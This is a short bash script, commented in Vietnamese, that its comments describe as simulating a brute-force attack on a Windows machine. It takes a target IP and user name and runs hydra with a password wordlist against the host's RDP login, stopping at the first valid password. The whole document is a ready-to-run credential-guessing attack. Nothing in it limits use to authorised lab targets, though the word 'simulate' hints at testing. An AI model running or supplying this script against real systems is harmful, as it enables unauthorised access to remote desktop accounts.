#!/bin/bash
# Script để mô phỏng tấn công Brute Force vào máy Windows
# Sử dụng: ./brute_force_attack.sh <IP_MUY_TIÊU> <USER>

TARGET_IP=$1
USER=$2
PASSLIST="./wordlists/passwords.txt"

echo "[+] Bắt đầu tấn công Brute Force vào $TARGET_IP..."
hydra -l $USER -P $PASSLIST $TARGET_IP rdp -vV -f